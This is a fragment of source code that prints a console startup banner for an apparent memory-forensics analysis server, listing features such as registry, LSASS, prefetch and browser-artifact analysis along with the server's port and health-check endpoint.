║  ✓ Registry Hive Analysis                                        ║
║  ✓ LSASS Credential Extraction                                   ║
║  ✓ Timeline Generation                                           ║
║  ✓ Malware Indicator Scanning                                    ║
║  ✓ IAT/Inline Hook Detection                                     ║
║  ✓ Kernel Driver Analysis                                        ║
║  ✓ YARA-like String Search                                       ║
║  ✓ Prefetch Analysis                                             ║
║  ✓ Browser Artifact Extraction                                   ║
║  ✓ Volatility Plugin Interface                                   ║
║  ✓ Memory Dump Validation                                        ║
║                                                                  ║
╠══════════════════════════════════════════════════════════════════╣
║  Server running on port: ${server.port.toString().padEnd(46)}║
║  Health check: GET /health                                       ║
║  Documentation: See README.md for API usage                       ║
╚══════════════════════════════════════════════════════════════════╝
`);
